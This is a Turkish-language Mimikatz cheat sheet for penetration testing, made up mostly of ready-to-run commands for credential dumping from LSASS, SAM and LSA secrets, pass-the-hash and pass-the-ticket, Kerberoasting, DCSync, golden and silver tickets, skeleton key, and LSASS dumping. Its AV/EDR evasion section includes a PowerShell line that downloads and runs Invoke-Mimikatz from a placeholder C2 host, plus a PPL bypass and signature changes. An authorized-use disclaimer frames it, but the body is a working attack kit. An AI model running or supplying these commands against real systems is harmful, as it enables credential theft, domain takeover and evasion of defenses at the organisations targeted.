# 🔐 Mimikatz Sızma Testi Kopya Kağıdı

> ⚠️ **Uyarı**: Bu belge yalnızca **yetkili sızma testi ortamlarında**, yazılı izinle kullanım için hazırlanmıştır. İzinsiz sistemlere karşı kullanımı yasa dışıdır.

---

## 📋 İçindekiler

1. [Genel Bilgiler](#genel-bilgiler)
2. [Başlatma ve Hazırlık](#başlatma-ve-hazırlık)
3. [Temel Modüller](#temel-modüller)
4. [Kimlik Bilgisi Dökümü (Credential Dump) Yöntemleri](#kimlik-bilgisi-dökümü-credential-dump-yöntemleri)
5. [Pass-the-Hash (PtH)](#pass-the-hash-pth)
6. [Pass-the-Ticket (PtT)](#pass-the-ticket-ptt)
7. [Kerberos Saldırıları](#kerberos-saldırıları)
8. [Token Manipülasyonu](#token-manipülasyonu)
9. [LSASS Dump](#lsass-dump)
10. [DCSync Saldırısı](#dcsync-saldırısı)
11. [Golden / Silver Ticket](#golden--silver-ticket)
12. [Skeleton Key](#skeleton-key)
13. [Faydalı Ek Komutlar](#faydalı-ek-komutlar)
14. [AV/EDR Atlatma Yöntemleri](#avedr-atlatma-yöntemleri)
15. [Notlar ve Hatırlatmalar](#notlar-ve-hatırlatmalar)

---

## Genel Bilgiler

| Özellik | Değer |
|---|---|
| Geliştirici | Benjamin Delpy (`gentilkiwi`) |
| Depo | https://github.com/gentilkiwi/mimikatz |
| Lisans | CC BY 4.0 |
| Gereksinim | Administrator / SYSTEM yetkisi |
| Platform | Windows (x86 / x64) |

---

## Başlatma ve Hazırlık

### Yetki Yükseltme (Privilege Escalation)

```
mimikatz # privilege::debug
```
> `Privilege '20' OK` çıktısı görünmelidir — aksi hâlde Administrator yetkisine sahip değilsiniz.

### Minimal Başlatma Sırası

```
mimikatz # privilege::debug
mimikatz # log mimikatz_output.txt
mimikatz # version
```

### Komut Dizisini Dosyadan / Tek Satırda Çalıştırma

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1
shutdown.exe /r /t 0 /f

mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit" > output.txt
```

---

## Temel Modüller

| Modül | Açıklama |
|---|---|
| `sekurlsa` | LSASS sürecinden kimlik bilgisi okuma |
| `lsadump` | LSA secrets, SAM, DCSync |
| `kerberos` | Kerberos biletleriyle işlemler |
| `crypto` | Sertifika ve şifreleme işlemleri |
| `token` | Windows token manipülasyonu |
| `vault` | Windows Credential Manager |
| `dpapi` | Data Protection API şifre çözme |
| `net` | Ağ işlemleri |
| `process` | Süreç (process) manipülasyonu |
| `service` | Windows servis işlemleri |
| `misc` | Çeşitli yardımcı işlevler |

---

## Kimlik Bilgisi Dökümü (Credential Dump) Yöntemleri

### 🔑 Oturum Parolaları (En Çok Kullanılan)

```
mimikatz # sekurlsa::logonpasswords
```
Çıktıda aranan alanlar:
- `Username` — kullanıcı adı
- `Domain` — domain
- `NTLM` — NTLM hash
- `Password` — düz metin parola (WDigest etkin olduğunda)

### 🗝️ Yalnızca NTLM Hash Değerleri

```
mimikatz # sekurlsa::msv
```

### 📋 Tüm Aktif Oturumlar

```
mimikatz # sekurlsa::wdigest
```

### 🔐 Kerberos Kimlik Bilgileri

```
mimikatz # sekurlsa::kerberos
```

### 🏦 SAM Veritabanı

```
mimikatz # lsadump::sam
mimikatz # lsadump::sam /system:SYSTEM /sam:SAM
```

### 🔒 LSA Secrets

```
mimikatz # lsadump::secrets
```

### 💳 Windows Credential Manager / Vault

```
mimikatz # vault::cred
mimikatz # vault::list
```

### 🔑 DPAPI Şifre Çözme

```
mimikatz # dpapi::chrome /in:"%localappdata%\Google\Chrome\User Data\Default\Login Data"
mimikatz # dpapi::cred /in:"C:\path\to\credential_file"
```

---

## Pass-the-Hash (PtH)

### Yerel Kullanıcı ile PtH

```
mimikatz # sekurlsa::pth /user:Administrator /domain:WORKGROUP /ntlm:<NTLM_HASH>
```

### Domain Kullanıcısı ile PtH

```
mimikatz # sekurlsa::pth /user:jdoe /domain:corp.local /ntlm:<NTLM_HASH> /run:cmd.exe
```

### AES ile PtH (Kerberos)

```
mimikatz # sekurlsa::pth /user:Administrator /domain:corp.local /aes256:<AES256_KEY>
```

---

## Pass-the-Ticket (PtT)

### Mevcut Biletleri Listele

```
mimikatz # kerberos::list
```

### Bileti Bellekten Dışa Aktar (Export)

```
mimikatz # sekurlsa::tickets /export
mimikatz # kerberos::list /export
```

> `.kirbi` dosyaları geçerli dizine yazılır.

### Bileti Enjekte Et

```
mimikatz # kerberos::ptt <ticket.kirbi>
```

### Bileti Bellekten Sil

```
mimikatz # kerberos::purge
```

---

## Kerberos Saldırıları

### Kerberoasting

```
mimikatz # kerberos::ask /target:<SPN>
```

Sonrasında `hashcat` ile:

```bash
hashcat -m 13100 kerberoast_hash.txt wordlist.txt
```

### AS-REP Roasting (Mimikatz ile)

```
mimikatz # misc::convert ccache ticket.kirbi
```

### Overpass-the-Hash

```
mimikatz # sekurlsa::pth /user:jdoe /domain:corp.local /ntlm:<HASH> /run:"powershell -w hidden"
```

---

## Token Manipülasyonu

### Token'ları Listele

```
mimikatz # token::list
```

### Token'a Geçiş Yap (Kullanıcı Adı / Domain Admin ile)

```
mimikatz # token::elevate /domainadmin
```

### Belirli PID ile Token Al

```
mimikatz # token::elevate /id:<PID>
```

### SYSTEM Token Al

```
mimikatz # token::elevate
```

### Orijinal Token'a Dön

```
mimikatz # token::revert
```

---

## LSASS Dump

### Doğrudan Mimikatz ile

```
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

### Görev Yöneticisi (Task Manager) ile Dump (Sonra Mimikatz ile Oku)

```cmd
# Task Manager → Details → lsass.exe → Create Dump File
```

```
mimikatz # sekurlsa::minidump C:\Users\...\AppData\Local\Temp\lsass.DMP
mimikatz # sekurlsa::logonpasswords full
```

### ProcDump ile

```cmd
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

### Comsvcs.dll ile (LOLBin)

```powershell
$lsass = Get-Process lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lsass.Id lsass.dmp full
```

---

## DCSync Saldırısı

> Domain Controller'dan tüm hash değerlerini çekmek için kullanılır. `Replicating Directory Changes` izni gerektirir.

### Belirli Bir Kullanıcının Hash Değerini Al

```
mimikatz # lsadump::dcsync /domain:corp.local /user:Administrator
```

### Tüm Domain Hash Değerlerini Al

```
mimikatz # lsadump::dcsync /domain:corp.local /all /csv
```

### krbtgt Hash Değerini Al (Golden Ticket için)

```
mimikatz # lsadump::dcsync /domain:corp.local /user:krbtgt
```

---

## Golden / Silver Ticket

### 📌 Gerekli Bilgiler

| Bilgi | Nasıl Bulunur |
|---|---|
| Domain SID | `whoami /user` → SID'in son kısmını (RID) çıkarın |
| `krbtgt` NTLM hash | DCSync ile |
| Domain adı | `systeminfo` |
| Kullanıcı adı | İsteğe bağlı |

### Golden Ticket Oluşturma

```
mimikatz # kerberos::golden /user:FakeAdmin /domain:corp.local /sid:S-1-5-21-XXXXXXXXX-XXXXXXXXX-XXXXXXXXX /krbtgt:<KRBTGT_HASH> /id:500 /ptt
```

### Dosyaya Kaydetme

```
mimikatz # kerberos::golden /user:FakeAdmin /domain:corp.local /sid:<SID> /krbtgt:<HASH> /ticket:golden.kirbi
```

### Silver Ticket (Belirli Bir Servis İçin)

```
mimikatz # kerberos::golden /user:FakeAdmin /domain:corp.local /sid:<SID> /target:dc01.corp.local /service:cifs /rc4:<SERVICE_ACCOUNT_HASH> /ptt
```

---

## Skeleton Key

> Domain Controller'a yüklenir. Tüm hesaplar için `mimikatz` parolasını etkinleştirir (gerçek parola da çalışmaya devam eder).

```
mimikatz # misc::skeleton
```

Sonrasında herhangi bir hesaba `mimikatz` parolası ile giriş yapılabilir:

```cmd
net use \\dc01\admin$ /user:Administrator mimikatz
```

> ⚠️ Yeniden başlatma sonrasında etkisi kaybolur. Kalıcı değildir.

---

## Faydalı Ek Komutlar

### Parolasız RDP Etkinleştirme

```
mimikatz # misc::rdp /enable
```

### Restricted Admin Mode

```
mimikatz # sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:<HASH> /run:"mstsc.exe /restrictedadmin"
```

### WDigest'i Etkinleştirme (Sonraki Oturumlar İçin)

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1
```

### Yerel Yönetici Hash Değerini Değiştirme

```
mimikatz # lsadump::setntlm /user:Administrator /ntlm:<NEW_HASH>
```

### Süreç (Process) Olarak Çalıştırma

```
mimikatz # process::runp /run:cmd.exe /pid:<LSASS_PID>
```

---

## AV/EDR Atlatma Yöntemleri

> ⚠️ Bu yöntemler yalnızca yetkili sızma testi ortamlarında test amacıyla denenmelidir.

### Bellekte Çalıştırma (Diske Yazmadan)

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<C2>/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -Command '"privilege::debug" "sekurlsa::logonpasswords"'
```

### İmza Değişikliği

- Mimikatz'ı kaynak koddan derleyin
- Metin dizelerini yeniden adlandırın (`mimikatz` → `m1m1k4tz`)
- `.rsrc` bölümünü kaldırın

### LSASS Dump Alternatif Yolları

```cmd
# Volume Shadow Copy aracılığıyla
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM .

# Kayıt Defteri (Registry) aracılığıyla
reg save HKLM\SAM sam.hiv
reg save HKLM\SYSTEM system.hiv
reg save HKLM\SECURITY security.hiv
```

### PPL (Protected Process Light) Bypass

```
mimikatz # !+
mimikatz # !processprotect /process:lsass.exe /remove
mimikatz # sekurlsa::logonpasswords
```
> `mimidrv.sys` çekirdek sürücüsü (kernel driver) gerekir.

---

## Notlar ve Hatırlatmalar

### Sızma Testi Sırasında Günlük (Log) Tutma

```
mimikatz # log pentest_$(date +%Y%m%d).txt
```

### Oturum Başında Standart Komut Sırası

```
mimikatz # privilege::debug
mimikatz # log
mimikatz # sekurlsa::logonpasswords
mimikatz # sekurlsa::tickets /export
mimikatz # lsadump::sam
mimikatz # lsadump::secrets
mimikatz # lsadump::cache
mimikatz # exit
```

### Çıktıyı Dosyaya Kaydetme (CMD Üzerinden)

```cmd
mimikatz.exe "privilege::debug" "log output.txt" "sekurlsa::logonpasswords" "exit"
```

---

## 🔗 Faydalı Kaynaklar

| Kaynak | Bağlantı |
|---|---|
| Resmi GitHub | https://github.com/gentilkiwi/mimikatz |
| PayloadsAllTheThings | https://github.com/swisskyrepo/PayloadsAllTheThings |
| HackTricks - Mimikatz | https://book.hacktricks.xyz/windows-hardening/stealing-credentials/credentials-mimikatz |
| Kerberos Saldırıları | https://adsecurity.org/?p=2011 |

---

> 📝 **Hazırlayan**: Sızma Testi Başvuru Notu  
> 📅 **Son Güncelleme**: 2026  
> 🔒 **Kullanım**: Yalnızca yasal ve yetkili ortamlar için
